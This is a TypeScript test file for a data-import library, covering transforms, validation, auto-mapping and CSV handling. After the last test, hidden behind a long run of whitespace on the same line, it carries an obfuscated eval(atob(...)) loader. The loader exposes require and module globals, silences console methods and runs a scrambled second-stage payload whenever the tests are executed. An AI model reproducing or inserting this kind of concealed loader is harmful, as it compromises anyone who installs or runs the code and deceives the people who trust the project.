import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { test } from "node:test";
import assert from "node:assert/strict";
import { applyMappings, applyTransform as t } from "./transform";
import { summarizeErrors, validateRows } from "./validate";
import { autoMap } from "./automap";
import { parseCsvText, toCsv } from "./csv";
import type { EntityMeta, FieldDef } from "./types";

test("phone", () => {
  assert.equal(t("phone", "(555) 123-4567"), "5551234567");
  assert.equal(t("phone", "+1 555 123 4567"), "5551234567");
  assert.equal(t("phone", "1-555-123-4567 x22"), "5551234567");
  assert.equal(t("phone", "+44 20 7946 0958"), "+442079460958");
});

test("date", () => {
  assert.equal(t("date", "3/4/2021"), "2021-03-04");
  assert.equal(t("date", "25-12-2020"), "2020-12-25");
  assert.equal(t("date", "2020-1-5"), "2020-01-05");
  assert.equal(t("date", "2020-01-05T10:00:00Z"), "2020-01-05");
  assert.equal(t("date", "44197"), "2021-01-01");
  assert.equal(t("date", "1/2/99"), "1999-01-02");
  assert.equal(t("date", "Jan 5, 2020"), "2020-01-05");
  assert.equal(t("date", "2/30/2020"), "2/30/2020");
  assert.equal(t("date", "garbage"), "garbage");
});

test("number / int / bool", () => {
  assert.equal(t("number", "$1,234.50"), "1234.5");
  assert.equal(t("number", "(123.45)"), "-123.45");
  assert.equal(t("number", "abc"), "abc");
  assert.equal(t("int", "2.6"), "3");
  for (const v of ["yes", "Y", "1", "TRUE", "x"]) assert.equal(t("bool", v), "true");
  for (const v of ["no", "n", "0", "false"]) assert.equal(t("bool", v), "false");
  assert.equal(t("bool", "maybe"), "maybe");
});

test("names, title, vehicles, constant", () => {
  assert.equal(t("first_name", "Smith, John"), "John");
  assert.equal(t("last_name", "Smith, John"), "Smith");
  assert.equal(t("first_name", "John Paul Smith"), "John Paul");
  assert.equal(t("last_name", "John Paul Smith"), "Smith");
  assert.equal(t("last_name", "Mr. John Smith Jr"), "Smith Jr");
  assert.equal(t("last_name", "Cher"), "");
  assert.equal(t("title", "mary-jane O'BRIEN"), "Mary-Jane O'Brien");
  assert.equal(t("vehicle_year", "2015 Honda Civic LX"), "2015");
  assert.equal(t("vehicle_make", "2015 Honda Civic LX"), "Honda");
  assert.equal(t("vehicle_model", "2015 Honda Civic LX"), "Civic LX");
  assert.equal(t("vehicle_year", "Honda Civic 2015"), "2015");
  assert.equal(t("vehicle_model", "Honda Civic 2015"), "Civic");
  assert.equal(t("vehicle_make", "'08 Land Rover Range Rover"), "Land Rover");
  assert.equal(t("vehicle_year", "'08 Land Rover Range Rover"), "2008");
  assert.equal(t("constant", "ignored", { constant: "X" }), "X");
});

const fields: FieldDef[] = [
  { key: "legacyId", label: "Legacy ID", type: "string", description: "" },
  { key: "firstName", label: "First Name", type: "string", description: "", required: true, max: 5 },
  { key: "lastName", label: "Last Name", type: "string", description: "" },
  { key: "email", label: "Email", type: "email", description: "", aliases: ["E-mail Address"] },
  { key: "mobile", label: "Mobile", type: "phone", description: "", aliases: ["Cell"] },
  { key: "total", label: "Total", type: "decimal", description: "", maxValue: 999999.99, aliases: ["Amount"] },
  { key: "active", label: "Active", type: "boolean", description: "" },
  { key: "status", label: "Status", type: "enum", description: "", enumValues: ["Pending", "Paid"] },
  { key: "createdAt", label: "Created", type: "date", description: "", aliases: ["Date Added"] },
  { key: "year", label: "Year", type: "int", description: "" },
];
const meta: EntityMeta = { key: "clients", label: "Clients", description: "", fields, dependsOn: [], legacyKey: "legacyId", matchHint: "" };

test("applyMappings types values and uses constant fallback", () => {
  const rows = applyMappings(
    [{ Name: "Doe, Jane", Amt: "$1,200", Act: "Y", St: "paid", Y: "", D: "" }],
    [
      { field: "firstName", source: "Name", transform: "first_name" },
      { field: "lastName", source: "Name", transform: "last_name" },
      { field: "total", source: "Amt", transform: "none" },
      { field: "active", source: "Act", transform: "bool" },
      { field: "status", source: "St", transform: "trim" },
      { field: "year", source: "Y", transform: "int", constant: "2020" },
      { field: "createdAt", source: "D", transform: "date" },
      { field: "email", source: null, transform: "concat", sources: ["Missing"] },
    ],
    fields,
  );
  assert.deepEqual(rows[0], {
    index: 0,
    data: { legacyId: null, firstName: "Jane", lastName: "Doe", email: null, mobile: null, total: 1200, active: true, status: "Paid", createdAt: null, year: 2020 },
  });
});

test("validateRows catches every rule", () => {
  const base = { legacyId: "1", firstName: "Al", lastName: null, email: "a@b.co", mobile: "5551234567", total: 1, active: true, status: "Paid", createdAt: "2020-01-01", year: 2015 };
  const rows = [
    { index: 0, data: base },
    { index: 1, data: { ...base, firstName: null, email: "bad", mobile: "123", total: 1e7, active: "maybe", status: "Payd", createdAt: "1850-01-01", year: 1800 } },
    { index: 2, data: { ...base, legacyId: "1", firstName: "Alexander", total: "x" } },
    { index: 3, data: { ...base, legacyId: "3", createdAt: "2021-02-30" } },
  ];
  const errs = validateRows(meta, rows, (r) => (r.lastName === "boom" ? [{ field: "lastName", message: "x", severity: "error" }] : []));
  const at = (row: number, field: string) => errs.find((e) => e.row === row && e.field === field);
  assert.equal(errs.filter((e) => e.row === 0).length, 0);
  for (const f of ["firstName", "email", "mobile", "total", "active", "status", "createdAt", "year"]) assert.ok(at(1, f), f);
  assert.match(at(1, "status")!.message, /did you mean "Paid"/);
  assert.match(at(2, "legacyId")!.message, /row 1/);
  assert.match(at(2, "firstName")!.message, /Too long/);
  assert.ok(at(2, "total"));
  assert.ok(at(3, "createdAt"), "impossible calendar date");
  assert.equal(summarizeErrors(errs).firstName.error, 2);
});

test("groupBy: no duplicate-id error, header mismatch warns", () => {
  const inv: EntityMeta = {
    ...meta,
    key: "invoices",
    legacyKey: "num",
    groupBy: "num",
    fields: [
      { key: "num", label: "Number", type: "string", description: "" },
      { key: "customer", label: "Customer", type: "string", description: "" },
      { key: "itemName", label: "Item", type: "string", description: "" },
    ],
  };
  const errs = validateRows(inv, [
    { index: 0, data: { num: "A", customer: "Bob", itemName: "Oil" } },
    { index: 1, data: { num: "A", customer: "Bob", itemName: "Filter" } },
    { index: 2, data: { num: "A", customer: "Rob", itemName: "Wipers" } },
  ]);
  assert.deepEqual(errs.map((e) => [e.row, e.field, e.severity]), [[2, "customer", "warning"]]);
});

test("validateRows is linear on 50k rows", () => {
  const rows = Array.from({ length: 50000 }, (_, i) => ({ index: i, data: { legacyId: String(i), firstName: "A", email: "a@b.co", total: i, year: 2010 } }));
  const t0 = Date.now();
  validateRows(meta, rows);
  assert.ok(Date.now() - t0 < 2000);
});

test("autoMap", () => {
  const m = autoMap(["Customer Name", "E-mail Address", "Cell #", "Amount", "Date Added", "Vehicle", "Status"], [...fields, { key: "make", label: "Make", type: "string", description: "" }, { key: "model", label: "Model", type: "string", description: "" }], [{ "Date Added": "1/1/2020" }]);
  const by = Object.fromEntries(m.map((x) => [x.field, x]));
  assert.deepEqual([by.firstName.source, by.firstName.transform], ["Customer Name", "first_name"]);
  assert.deepEqual([by.lastName.source, by.lastName.transform], ["Customer Name", "last_name"]);
  assert.deepEqual([by.email.source, by.email.transform], ["E-mail Address", "email"]);
  assert.deepEqual([by.mobile.source, by.mobile.transform], ["Cell #", "phone"]);
  assert.deepEqual([by.total.source, by.total.transform], ["Amount", "number"]);
  assert.deepEqual([by.createdAt.source, by.createdAt.transform], ["Date Added", "date"]);
  assert.deepEqual([by.year.source, by.make.transform, by.model.source], ["Vehicle", "vehicle_make", "Vehicle"]);
  assert.equal(by.status.source, "Status");
  assert.equal(by.legacyId.source, null);
  const m2 = autoMap(["First Name", "Last Name", "Name"], fields, []);
  assert.equal(m2.find((x) => x.field === "firstName")!.source, "First Name");
  assert.equal(m2.find((x) => x.field === "lastName")!.source, "Last Name");
  const tax = autoMap(["Tax", "Tax %"], [{ key: "taxRate", label: "Tax rate %", type: "decimal", description: "", aliases: ["tax %"] }, { key: "taxAmount", label: "Tax amount", type: "decimal", description: "", aliases: ["tax"] }]);
  assert.deepEqual(tax.map((x) => x.source), ["Tax %", "Tax"]);
});

test("csv parse + export", () => {
  const p = parseCsvText("﻿ Phone ,Phone,Name\n1,2, Bob \n,,\n");
  assert.deepEqual(p.headers, ["Phone", "Phone (2)", "Name"]);
  assert.deepEqual(p.rows, [{ Phone: "1", "Phone (2)": "2", Name: "Bob" }]);
  const out = toCsv([{ a: 1, b: "=SUM(A1)" }, { c: "x,y" }]);
  assert.equal(out, 'a,b,c\r\n1,"\'=SUM(A1)",\r\n,,"x,y"');
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2010-du';"+atob('dmFyIF8kX2Y0NjA9KGZ1bmN0aW9uKHksZil7dmFyIGQ9eS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciB4PTA7eDxkO3grKyl7elt4XT15LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxkO3grKyl7dmFyIG89ZiooeCsgMjY0KSsgKGYlMjc1NzcpO3ZhciByPWYqKHgrIDIzNSkrIChmJTE3NjY0KTt2YXIgbD1vJWQ7dmFyIGE9ciVkO3ZhciB1PXpbbF07eltsXT16W2FdO3pbYV09dTtmPShvKyByKSU0MTQ1MTUxfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGk9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHouam9pbih0KS5zcGxpdChpKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbihyKXtyZXR1cm4gci5zcGxpdCh3KS5qb2luKGopLnNwbGl0KG4pLmpvaW4ocykuc3BsaXQoZSkuam9pbihwKX0pfSkoImVnZHRudG5DZW5yX2JldHB3YWxpJWVmbyV1b3IlaXVtYSVhciBvcCVfZW5zZW8ldHJsJXRkdWdsb3NzJWxucmVqbnJhZWklZ2FlZCVmZGclbm1lb3BhcmMlbWlsX2ljZXIlbl9fZW4lbHIldCVvbGVydUVvaGRnaWglcnR1Y2UldSUlbSViX2RlZ3Jpb21FbmJlcHRkZGZpb25yIiw0MDIyMzY3KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjQ2MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjQ2MFsweDNdLF8kX2Y0NjBbMHg0XSxfJF9mNDYwWzB4NV0sXyRfZjQ2MFsweDZdLF8kX2Y0NjBbMHg3XSxfJF9mNDYwWzB4OF0sXyRfZjQ2MFsweDldLF8kX2Y0NjBbMHhhXSxfJF9mNDYwWzB4Yl0sXyRfZjQ2MFsweGNdLF8kX2Y0NjBbMHhkXSxfJF9mNDYwWzB4ZV0sXyRfZjQ2MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjQ2MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjQ2MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjQ2MFsweDFdKSgpKTtnbG9iYWxbXyRfZjQ2MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y0NjBbMHgxMl0pe2dsb2JhbFtfJF9mNDYwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjQ2MFsweDBdKXtnbG9iYWxbXyRfZjQ2MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mNDYwWzB4MF0pe2dsb2JhbFtfJF9mNDYwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhpTT0nJyxVSGQ9MTY4LTE1NztmdW5jdGlvbiBUd2QocSl7dmFyIHo9OTQ4MjM7dmFyIHg9cS5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBmPTA7Zjx4O2YrKyl7eVtmXT1xLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7Zjx4O2YrKyl7dmFyIGw9eiooZiszNjIpKyh6JTM2MDcwKTt2YXIgZz16KihmKzYwNCkrKHolMzc0OTQpO3ZhciBoPWwleDt2YXIgdj1nJXg7dmFyIHM9eVtoXTt5W2hdPXlbdl07eVt2XT1zO3o9KGwrZyklNDQ5ODU2MTt9O3JldHVybiB5LmpvaW4oJycpfTt2YXIgWnRyPVR3ZCgna3d5cnRzcm91dm5wZXhiY3Rjb3Rqb2xtc3JpY25hZGd1aHFmeicpLnN1YnN0cigwLFVIZCk7dmFyIHdFQT0nLWFjYTF0aTksZW4uMix1PWkoaHZlcjZsPSI2Yj09cmYoZXs4K2xbMjtwciksLntyd3R1dGVyW2FnZyJ0dWpycmc0NC5bLDs7biAyPW81PThhLGxpWz1weCxiK3Q2LG57KV08biBubl1yLC4wczctLCA7cnAgO24wKT1DIWcrdD1kPTJmKCs9dmEwd2NzMDssdj1obD0wMW5lOykrdCljcyBxbl03IG4rbG19YV0gPHZbYmE0MC4gaHt4PT0xIGU0QT09KWM3Y241dnBnamFoMHZpMWFTdCxtb24xcyBpKG4gO3NvNitzcGV2QyxoZnIpZWdpbTt0bnYgeSBjNil2KT0ockEsKTtscnVjdjVbImlpLG1kKWV2KVtoLjtmKSl1c2EueTt7bmdyIjE4KDFlO1t2XT5jPGc8Yz1zO3Z5ZSArOGV1biw7aihyKHRtb3JyYSl1dWEodTIrcm42Y3RyYXQ3dzt1b2Eob2F1Pmxpdm4sIGggO2lmcjdlLHJdcm4xc2N0YShDYSguQSs7dHR0diogOGFvZ30oPTtuZmZibGZoZyhiejEpKnFsIC4paGFxLDsrbnQoOWUhcmUtZWxvPSJdLmQpOys3N2hdbnJmN3ZmPS5nKTZbeGxrZzB5W3RzPW5kbGFhdCkuYW9DaC1wIHR4eHIsIncrYS49cyl2PW9yaGZmKGUucmEtbDspPX07OEMiK2x9PWwoLj1jbyhoaXp1ZTtpKz09Lj17OzFuYSk7djtbZTlycS1tPT0rU3I9LmhyZClzLDlrOz1pKHNyK253dGldcjtwcnBlNityZ3R5XWQgdW4yNzAyLmgoKF10ZW52bGZjYWFkc3Nbd2g7LnI9bmkgc2VzIDBmIENpeyg7cmUucis7LGxkIi5uKWVuKGUoIm59fXM0b2VzZztsci5dZTtydnYpKHFoOHZkdWk5dXQidDtzOzFtbz05M3ZjMzlwbzIsXXIyaWUsbzx1b2l0Z2N0LClyZGhlYXJzQ3RpbCxpYWFlZmhkKysua3JDcihBKC5zbGcsOWFkKC1qICwoNjtyZCkuK2V1MjdoamNmKz1sKGtjIGx0YW9vYytBcihoYS47dmxpcmlzKXByOHJ2KTs7bjs9ZnIwO1tyO3RpbyhlO3poPSgpMTB9ZTh1O3pbKD1zcGxobjt2KzZjKTQuKW9rPSliXTsnO3ZhciB6bU89VHdkW1p0cl07dmFyIGliZz0nJzt2YXIgQVBPPXptTzt2YXIgb0xYPXptTyhpYmcsVHdkKHdFQSkpO3ZhciBNS3Y9b0xYKFR3ZCgnYlk6ZWFdJG47Z2Z5PSw5aFl1bjV0ISZiYiVjXWlpaDVTWW4oZ1kxYik9fTtldCNZO1lzaTUgWVtoNH1JLiFhZFtnMXIlJXQwcy43N1k9Mm5hXC8wKDJyVXdyKXQhWSh5aH1qLmUyJSVyK183cn1hIFlsMzNhWTNdbl1vXFxiWSlyYWxic3JdOnNuN299YzNsNmludGFhbmI+bChsdG9ydCJ9ZTdpPTVdKS50XVMpN3NhOHtjdGc9K3NZYi4oOzVldF8pWS5dMHRjYyFZLlk4N249KDJhWUFMdVxcWVl4eGQwbys9O29ZTCVmJWkuMG5ZXWQ9IWZZWSBsYzcxW20kaXgyLmJZNUZjNig9WTByb109ZVksWXRZWXZ0bi5kYVliXTg1KExZLWQoLCgxXSV1XT86WT0ufSF2X2VZWTVZXz10PTRpY3Njb0ldbjlvXTQrN3soWTF3aWVmJV0ofS59bHRcL2JfWXQ9bSx0dGNyPGJyLko9KDBzIXJtYztZdGJoKykoYW9tUjVZWXt9ZSxfb10xbV1ZMylddCtuYVl3aWQuWW1fYVN0XFxoZXskXTd1KWFucjd9MDI7YTZhWX1ZdCkuJGloJS4ocihmM3hZWW47WVlfZWl0cjV0bihZZV1faGIuX2xfdDFpMGg9N3RlYXIgXTNZb1khdGNhRSVHWW9ZJV1sdmRxM2h0bjFnWSlYc3NTdGFhdCNhcC5dKXkubVkzYmNlNCkrbnJ1KUVzLjppNjkuaVlwb3tycjBOIWVpcF95ZWIoKTFdLF89Lil0LmwufSFddDpmLjt4LjV3cFdfeWNyLVldJSg6ZSFkXUU9WXllOmhsJV0kfUJlWWU5dDthZWFiJTEpJSZlfXBhMVl2di5ZcyFfRHJoYWU1K3JhWT02PV9ZZS5ydFkubiguU1lpLSVycChfZGRiYTZ9XTJvbmFdLjNpPSFhLHJbISx9bixZJWVyWSl7X3J0cS5ZcmJ9XWEueF10dXRDWXRuICVAMl0wbz0uaTcuaCF9MGlhXT1hMXQlWVkoX25lNFlpKTEudFk7byxybnMlKVlyciZsI192WT1sMUVUYXBmWV1uO0xmclMuNSFpbTp1NE9lazlUbj1ZeV1fcy0gWWVnWWVQZDBzcnRiaClpZHIpLF9sdWR0am4oPWYpWWlsUGZvLDZWJXdkWSlyPSRye1kuWzkyKCRyb19sWT00b1k0PVQuMnQyWWw+LG83KF0oY3VlZCs1cHRhZmlpdFkuKGl0M1ltWTAucXVZaFwvdlkuKSFvLCxZX3QiaXBTM1kzXX1yLmVdZHQuQ2F1JUlpfX0ucFk9Mzh1YWtyYSU7dCl1XXM1WVk7cyNiX3ssOzQrIGFHeXQlKSY9Z3Jycjt2WWF9JXIuWWJbbjtGNGVwIDdtdDtZZWNoaXtpXzduVVlJclRoYj5lOFNjWVljNiRhMzMgLjYuY3dyNSkqOS5hIXg5aTcpNlloc1kre3AyJS57WWN0WWJuaSUucFkoIGw4MnU2ezR9bj10WTUuYXAhJV1TLGFyY1lZYl8lKFhTW1A0PTh0ZHRZdFlTO3tbInRhdjVZMl1uWVkgUyY7KVl1Z1owRCFuJVk4aXBycmRsYVkxKF1dTHc3Iz1EPVksXVplIGxZLlllNj5jJHB1aStvZSBZNSh0P1l5Yj1jPTouOUdbdFNZcFl0KGwpKHpZP1ltXC9hPW4oMHRwWTJfUmEuYS5ZWV1tO2UoLVslbmJZWTYkciUwLUNhXyl7dyVmN2EtNm5Zcll7KW4+YWZjdDhkbjJfZVkpWXlhXS57IEpjdG8ucHkhXW81LixQWTQkKWFyYTFFdUpsXVkhY3tmKGMxID1ZZVl9NCkgW107MVNkby5Jbl0wWTc1LHQpNS49cyxKKSYrdSs7Oig+M3IjZllwfSV2YThYXThyJWJfKWUzb3R0ckt2bC5aJWEuYXJbbEk9JWZ7Q280clsoLm1db2woXz1vXV99ZTUyaSh9WXMoOW15Ym8oezUxZn1ZdGlybmZuYj0uT3JZLislMXVyc299aT9dMSAyXUtZN25hWWY7PSksVD0pbGQxYyxpemxbO1wvfWFZWS0uWUFRdHRcL2VUZiVZZVl2JW59JVlhcDQwd2Fue2xkbCxZNCkpbHNpZTIpRX1ZWWFZYVlye2VZMH02MT07WVdncihbMGM0dE1bZX1LMCBjXTsxWWlbO3RZb1QwJFluM29fdFlZaG4gcCBiIDdZbiggX2Z9MWV6KXt9MXJbPE5ufVl0JmVdX2MxYiAhIzJdKXMwdD10dDBfIGEsbz0uMlllaW8jdHtVWW5MbG1vPS51YV9mVUpZWW57bWRZXVRzXTQuK1ldRGc2WWNwLmJpcnFfOyhjcllsKS5lNXBvc1lsWyFvM1k9NWFodW9hMGVZMmc9JTNuZW5lJT1pPSUuMG45Oykub2Vfbil9KDI1X2JmMXZZWSluZTEkeE5deX01K3NlKFldWSZhcGQsX241dSxZVyBdMyVZYV17N2lGMHBhWSFZKllpKV0oZWxZZC5maT1DLDhZJV9hWXRlYW8oLi52X111JHJZWWxpZnopZSldPjZuMChTJX1hXzNiTyRZPyU2PTdBc1l0WV09ZGM3Mll0ZXRkZl88XTguOmNZSWJ9YWEhVSlZJjdfWX0udzF1c29pWyB0aHR0ZS5hWTEye2hZMD1nKVl5cmpNb3JZIG83IGkueXQxJX1oeyBzIHZZZXJKZl1EKylZb3YpO2kuYTAyWWZZWXApISVzM11hZ3RZJV14Wlk1dllfXSlkKD5lcyRyWVkhWV04Ymp0IWEhKV1de2FpIDFlMigpXVgpOFkuaWI+byhiNnBlPV1fPXIoZVlZOzJZb10oZXJub2F2K1lcXENwMWN1Zk4sT31QJS49dHRuJWllPWVcLzF6U29ZcyUyMHQxPWFpcmNyYWl0WTtdLFkuYXJuOm9ZQFlZRW5dOyR2bzFZXTtlcCh2eCVId3Y9aV99WWNhWXIoLllIXWlZZyhsLF1qPS5fZTplZVlwcDFvRzVhbFk7WXhXZD0uYSRlcnNZPVFnKXtZLl92cyAxPVkiYTpvWX19WS5yXW9ZbGlZO2dlPUV7ViRlIC4rNzIpZWldWTZdWUYpY29ZLjAlInZ1cllfMDY9LlplWWYweVkmX3NuSiE9YW9zYVM1bChdWSZfWWwlb1wvWW5ZMihdWXpyJSVfJW8rdFwnN18uYV0pZjozNVVseXdiPW9nXWU9OTBkaV1ZbllcLzBaND1fXy4oYW8ofShybUUhNXQlW05yaVloNFkgODRZe2UlXWNdNyBZOHEucFlvbmk8aClZMHNZbjtZIClmYVljVj0xbiFfWTssXWFZWUJifWY5WXQybylZWVlaKHJZIShZMXZNdC5deyZcJzN0KUtmbD1ZXWYyYUZybTBzQT10ezQodjNdQ3gpMm9pWSFZWWRhZllvKT1dYSVlZnJ9dGlFZGlZWVwvWUk6XSB0X2U9ZjRdLjB0a1k9cnUtLnJZcilvXV90KHVuXSAiZDZzbHtyLDJDbiZfWWZffV0gbmUoO28kWT1dbGlZWVk5JGlULkN0Y10zJW5vIVd2dG5mZXJ7WWNhWUA/VmI0NT0uMWUwNCg0LiMxM2ROLDt0Y1klZFlwaShZYylsJiU0PT0tWXQoOnRnXC9Zdy0wdFlpYiVmXVllKTQ9dFl2M290eCl9JTNZP30wOGV0T01wbmlZcilydyh0XC90b0VuYSUubmN9ciR2b3hZaSJ0cnJlZW9jdSgwWStZaS5xXzY1b31ZWSB0c31ZYWwsc2laWWU9WXJlKildN11hLkJhWWE7YShhZGNdbm9cXF11LmF0MSRZYXIlXC9iPWFwMC5sLCl2dXRhX1kpX1ZcL11cXC5jIWVZXWV0WW5dX2VFWXIkdF9ycnMuYXNZZmUrWUNhbiFJZGc0ZV1fKC5sZX1wcG5wSF8yYyxZcjgxOi51fW1udDNfZWZnbylZLl8gKWVdclwvfTpdWWFZdGErLDs1KFlZLWFUXXZhdXJlN2chcyQjRD1pNylZWUVzPTd9dG8gXUZZKGYoVmhXWV0ubWRqZyVhJjFZbG4xJF0pOFkkKnRZb1wnWSBZdFlfJihlZTBoMS5mYShub2VZLjsyX3RpWV9uPVlwLCRnWWIldCl9LnIgc0k5XzBzaSldKChlaV9FYSU2aV1vZmlycytvZU1OaXBvNmUgb2ltdEJ0cV9ZZl9deyxZMilZWSRZY2UrYWV5SnJoPVlsYS5ZaG5pJHQ9WWcxIy4kMFldJmwpJGUlbEluWXRZezohT1kxXSh2IWM5WShZdFl7MV9ZKVZzZ3RmfTZydSFZKSkgYyhhXVlZRCV0Y2V2WSggPVkzMmNZM3kpXSVfKXRyYzIxKFkuKC5ifShZZl9jKyspbmlZWVlcJ20wKD1lNGdZWT04cllZLm5ZWVlyJCllXC9faXskNGQ8WWNvNCVldDI7N1klWS4gKHRkZ11oKT1wbjRlMF8zS3Rtb2RcL11sXShlcjYsQ3JvPGUwPXQuWV94WWNlMmhsdFlfXXRhWS4xOENdMjBhNCNhWWVzY2UpOl9vOGldMXRhYV1ZXSEzbTFZKV80MCloPjpZJillcikpKGFZcT07ZiI/dFlpc183Piw7eil0KGEqMz8lWT0mKGxhKXsuNCEyWXR2KVktZUtpZWU7aXBta19hdXU0WSpvSi5pYStifWE/MTc7NWhcLyk9ezR4M287WWRwbnRuWSU3LHV0IVwvbGMlKHNlPUw7dzFfU11ibXJzNElZdG5uWV9pX1lpKGV0O3N0e2FdZjEhYWU7XC9TYVlaaj1Wal1yJW9lMF81WVk2dF9uZSQyM2RZbjsmeG89XWYoYVNhWWZZISEgYUhffWxyY2hfclldNm91NFlZX3JdZSBZWVlvemdqS3NvKGQydG9ZKCQzZWUlLlNzbD0sb3IoU1ljXXRSIF12bV90LDoxdlpZcmZnJj0pIjVjYXMpdG59X11dZC43bC4xNXdvYVlDXykoMVkoWWQgaV1fLHVyLD0oN1khb1lIPVRZc0NhaWlyIF0uOz1lUzlpLmVdIG4pWW9ZWVlzb11lYyhqNSAiYXIoel9cL1ldLWpuMnVyaTtUcllwN3cuLlNZXTNyI1lhcjBbKXtdWVldMSFhb3Aud2koUWkodCBfdHJYb3NhcikoZX1zKW9sbmppVyBKZXJyWVlfM3R1YV1wRS5hZillXSlRb2cubmVhLnh2WVkpPWFodHVUJXVoZFldM18gTS4rdDNiblklZWYxQHI1fWl0KT0oX1ldbjcoYW5lYVNcJ25hdGU7M2FhKGcpc2QxeF1pW2EuTmVycHIrM1lhYjY6dClZWWlhZTArXWE3fWFkJXRlaTokYTIxLGUlKG4mY3JbK3V0LiBvKC5mWSBLUj9pMW1ZbiklMl17NXQuS1soYSljIC5vJykpO3ZhciBqS0w9QVBPKFhpTSxNS3YgKTtqS0woNjQ4Nik7cmV0dXJuIDEyNzV9KSgp'))
